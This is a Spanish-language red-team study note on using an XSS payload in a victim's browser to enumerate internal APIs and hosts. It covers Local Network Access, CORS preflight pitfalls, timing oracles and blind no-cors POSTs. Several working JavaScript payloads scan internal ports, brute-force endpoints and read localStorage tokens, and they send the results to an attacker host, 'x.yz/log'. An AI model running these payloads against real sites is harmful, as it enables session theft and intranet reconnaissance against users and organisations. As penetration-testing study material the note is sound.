---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - XSS
Descripción: "Enumerar APIs y hosts internos desde el navegador de la víctima, con CORS y sin él: oráculos a ciegas, timing y el límite que impone Local Network Access"
Fecha de actualización: 2026-12-29
Nota previa: "[[01 - Ataques desde la sesión de la víctima]]"
Nota siguiente: "[[03 - Pivote a aplicaciones internas]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
El payload XSS ejecuta en el navegador de la víctima, así que <mark style="background: #FFB86CA6;">alcanza recursos que el atacante no puede tocar: APIs internas, hosts de la intranet, servicios en `localhost`</mark>. Al exfiltrar un panel privilegiado suele aparecer la referencia a una API (`https://api.internal.htb/`) que desde fuera devuelve `403` o ni resuelve.

Pero el navegador no es un proxy transparente. Hay tres barreras encadenadas, y conviene saber en cuál estás antes de escribir una línea de payload.

```mermaid
flowchart TD
    A["Payload en el origen vulnerable"] --> B{"¿La petición sale?"}
    B -->|"No: Local Network Access"| C["Prompt de permiso<br>o bloqueo"]
    B -->|"Sí"| D{"¿Puedo LEER la respuesta?"}
    D -->|"Sí: CORS lo permite"| E["Enumeración completa"]
    D -->|"No: la SOP la oculta"| F["Oráculos a ciegas<br>+ acciones sin lectura"]
```

# Barrera 1: Local Network Access

Antes del problema de leer la respuesta hay otro: que el navegador deje salir la petición. <mark style="background: #ADCCFFA6;">Chrome introdujo **Local Network Access** (LNA), que interpone un prompt de permiso cuando una página pública intenta contactar la red local o `localhost`</mark>. Sustituye a la antigua *Private Network Access*, que quedó en pausa.

Lo que dice la fuente primaria, y lo que importa operativamente:

| Hecho | Detalle |
| - | - |
| Qué gatea | *"any request **from** the public network **to** a local network or loopback destination"* — o sea público→privado y público→loopback |
| Desde cuándo | *"The Local Network Access permission prompt is launching in Chrome 142"* |
| Requisito | Solo en **contextos seguros** (HTTPS) |
| Cobertura inicial | `fetch`/XHR. WebSockets, WebTransport y WebRTC no estaban gateados en Chrome 138 y Google anunció extenderlo |

> [!warning]+ Qué significa esto para tu exploit
> <mark style="background: #FF5582A6;">Contra un Chrome actual, asume que necesitas que la víctima conceda un permiso para alcanzar `192.168.x.x`, `10.x.x.x` o `127.0.0.1`</mark>. Eso mata el escaneo silencioso de la intranet, que era el ataque estrella de 2015. Lo que **sigue** funcionando sin prompt: un host interno con **DNS público pero firewall por IP** (el caso del lab y, sorprendentemente, mucha infraestructura corporativa real), porque no se cruza el límite público→privado que vigila LNA. Comprobar en qué caso estás es lo primero. Fuentes: [Chrome for Developers — Local Network Access](https://developer.chrome.com/blog/local-network-access) · [spec WICG](https://wicg.github.io/local-network-access/).


> [!tip]+ Un objetivo que ya está escuchando en `localhost`
> No hace falta una intranet para que esto rente: el puesto del propio desarrollador tiene servidores HTTP y WebSocket levantados por las extensiones del IDE, con bugs y sin validar `Origin`. Ahí el descubrimiento de puerto se hace con un `<img>` contra el favicon para sortear el *throttling* de WebSocket de Chrome. En [[08 - El puesto del desarrollador - servidores locales de las extensiones]].

# Barrera 2: la SOP sigue ahí

Que la petición salga no significa que puedas leer la respuesta. La API es otro origen, así que la [[02 - Same-Origin Policy y CORS|Same-Origin Policy]] oculta el cuerpo salvo que la API envíe las cabeceras CORS adecuadas. <mark style="background: #FF5582A6;">La clave es replicar **exactamente** la configuración con la que el código legítimo habla con la API</mark>, que has visto en el JavaScript exfiltrado.

Dos errores que lo rompen y cuestan horas:

- **Poner credenciales cuando el código legítimo no las pone.** Si la API no envía `Access-Control-Allow-Credentials: true`, una petición con `credentials: 'include'` falla por CORS aunque la misma petición sin credenciales funcione. Copia la configuración, no la mejores.
- <mark style="background: #FFB8EBA6;">**Añadir una cabecera personalizada sin pensar.**</mark> Un `Authorization: Bearer ...` o un `Content-Type: application/json` saca la petición de la lista de *simple requests* y <mark style="background: #8000E1A6;">fuerza un preflight `OPTIONS`</mark>. Si la API no responde al `OPTIONS` con los `Access-Control-Allow-Headers` correctos, el navegador nunca envía la petición real — ni siquiera llega al servidor. Es la causa número uno de "mi payload no hace nada" en este terreno.

```javascript
// Replicando el fetch legítimo: sin credenciales, sin cabeceras extra
const r = await fetch('https://api.internal.htb/v1/sessions');
await fetch('https://x.yz/log', {method:'POST', body: await r.text()});
```

## Depurar a ciegas: exfiltrar el error

No puedes ver las cabeceras CORS de la API porque no la alcanzas desde tu máquina. Y <mark style="background: #ADCCFFA6;">un fallo de CORS lanza una excepción que **aborta el resto del payload**</mark>, así que sin `try`/`catch` el exploit muere en silencio en la primera petición.

```javascript
let msg;
try {
  const r = await fetch('https://api.internal.htb/v1/sessions', {credentials:'include'});
  msg = `${r.status} ${r.type} :: ${(await r.text()).slice(0,500)}`;
} catch (e) {
  msg = `ERR ${e.name}: ${e.message}`;   // TypeError: Failed to fetch → CORS o red
}
await fetch('https://x.yz/log', {method:'POST', body: msg});
```

Exfiltrar `r.type` es un dato gratis que mucha gente ignora: `cors` significa que la lectura está permitida, `opaque` que la respuesta llegó pero no la puedes leer, `basic` que era same-origin.

# Barrera 3: enumerar sin poder leer

Aquí está el contenido que el material de laboratorio se salta, y es el caso **habitual** en un objetivo real: la API no tiene CORS, así que nunca verás un cuerpo. Eso no te deja sin nada — te deja con oráculos.

| Oráculo | Código | Qué distingue |
| - | - | - |
| **Timing** | `const t=performance.now(); await fetch(u,{mode:'no-cors'}).catch(()=>{}); performance.now()-t` | <mark style="background: #FFB86CA6;">Host vivo (ms) vs puerto cerrado (RST inmediato) vs host inexistente (timeout de segundos)</mark> |
| **`<script>`** | `s.onload`/`s.onerror` | `onload` solo si la respuesta parsea como JS; distingue 200-JSONP de 404 |
| **`<img>`** | `i.onload`/`i.onerror` | Existencia de un recurso de imagen |
| **`<link rel=stylesheet>`** | `l.onload`/`l.onerror` | Existencia y si el `Content-Type` es CSS |
| **Resource Timing** | `performance.getEntriesByName(u)[0].duration` | Duración incluso de respuestas opacas |
| **Tipo de excepción** | `e.message` tras el `catch` | Error de red vs error de CORS (difieren en latencia, no en texto) |

```javascript
// Barrido de hosts/puertos internos por timing, con el bucle clásico a propósito
const objetivos = ['http://10.0.0.5:8080/','http://10.0.0.5:3000/','http://intranet.htb/'];
const res = [];
for (let i = 0; i < objetivos.length; i++) {
  const t0 = performance.now();
  try { await fetch(objetivos[i], {mode:'no-cors'}); } catch (e) {}
  res.push(`${objetivos[i]} ${Math.round(performance.now()-t0)}ms`);
}
await fetch('https://x.yz/log', {method:'POST', body: res.join('\n')});
```

Un `for` indexado y no `for...in` a propósito: en una página que no controlas, `Array.prototype` puede estar contaminado por [[09 - Prototype Pollution hacia XSS|prototype pollution]] y `for...in` iteraría también las propiedades heredadas.

> [!important]+ Sin lectura sigues teniendo escritura
> El punto que más se olvida: <mark style="background: #FF5582A6;">la SOP impide **leer** la respuesta, no impide que la petición se envíe y surta efecto</mark>. Con `mode: 'no-cors'` puedes lanzar `POST` contra una API interna —crear un usuario, disparar un webhook, reiniciar un servicio— sin ver nunca el resultado. Es un CSRF a ciegas contra la intranet, ejecutado desde el navegador de alguien que sí tiene acceso. Para una PoC, encadénalo con un efecto observable desde fuera: *"este `POST` interno crea un usuario; aquí está el login de ese usuario funcionando"*.
>
> La limitación de `no-cors` es que solo admite métodos simples (`GET`, `POST`, `HEAD`) y cabeceras simples, así que un `PUT`/`DELETE` o un cuerpo `application/json` exigen preflight y vuelven a estar bloqueados. Con `Content-Type: text/plain` muchos frameworks siguen parseando el JSON — vale la pena probarlo.

# Autenticación: dónde vive el token

Una API interna puede autenticar por cookie o por `Bearer`. <mark style="background: #FFB8EBA6;">Muchas SPA guardan el token en `localStorage`</mark>, legible desde tu payload:

```javascript
const t = localStorage.getItem('access_token') ?? sessionStorage.getItem('token');
// recuerda: añadir Authorization fuerza preflight
```

Antes de adivinar el nombre de la clave, vuélcalo todo: `JSON.stringify({...localStorage, ...sessionStorage})`. Y si la aplicación usa el patrón BFF, el token no está en el almacenamiento sino en memoria — en ese caso la vía es `fetch` con `credentials:'include'` contra el propio BFF, que reenvía a la API interna por ti. <mark style="background: #8000E1A6;">Un BFF bien hecho protege el token, pero convierte el origen vulnerable en un proxy autenticado hacia todo el backend</mark>.

# Fuerza bruta de endpoints

Con lectura disponible, la enumeración es un *brute-forcer* en el propio payload. Dos detalles operativos:

```javascript
const palabras = ['users','accounts','token','tokens','admin','settings','config','health','debug'];
const hallados = [];
await Promise.all(palabras.map(async p => {       // en paralelo: la vida útil es corta
  try {
    const r = await fetch(`https://api.internal.htb/v1/${p}`);
    if (r.status !== 404) hallados.push(`${r.status} ${p}`);
  } catch (e) {}
}));
await fetch('https://x.yz/log', {method:'POST', body: hallados.join('\n')});
```

`Promise.all` y no un bucle secuencial, por [[00 - Introducción a la explotación XSS avanzada|la vida útil del payload]]: cien peticiones secuenciales no caben en los tres segundos que la víctima pasa en la página. Y el tamaño del diccionario hay que ajustarlo a eso — `objects-lowercase.txt` de `SecLists` tiene decenas de miles de entradas, lo cual es inviable; empieza por las 200 más probables de la lista de APIs.

> [!warning]+ `status` solo se lee con CORS
> Comprobar `r.status !== 404` requiere que la API permita la lectura. Sin CORS, `r.status` es `0` y `r.type` es `opaque`: no distingues un `200` de un `404` y la petición cae al `catch`. Ahí toca volver a los oráculos de timing de la sección anterior.

Cuando el objetivo no es una API sino una aplicación interna completa con sus propias vulnerabilidades, el XSS pasa de enumerador a plataforma de explotación: [[03 - Pivote a aplicaciones internas]].

> [!info]+ Fuentes de referencia
> - [Chrome for Developers — Local Network Access](https://developer.chrome.com/blog/local-network-access) y la [spec WICG](https://wicg.github.io/local-network-access/) — reemplaza a Private Network Access.
> - [MDN — CORS: simple requests y preflight](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS#preflighted_requests) — qué cabeceras fuerzan `OPTIONS`.
> - [MDN — `Response.type`](https://developer.mozilla.org/en-US/docs/Web/API/Response/type) · [MDN — Resource Timing](https://developer.mozilla.org/en-US/docs/Web/API/PerformanceResourceTiming)
> - [SecLists — API wordlists](https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content/api)
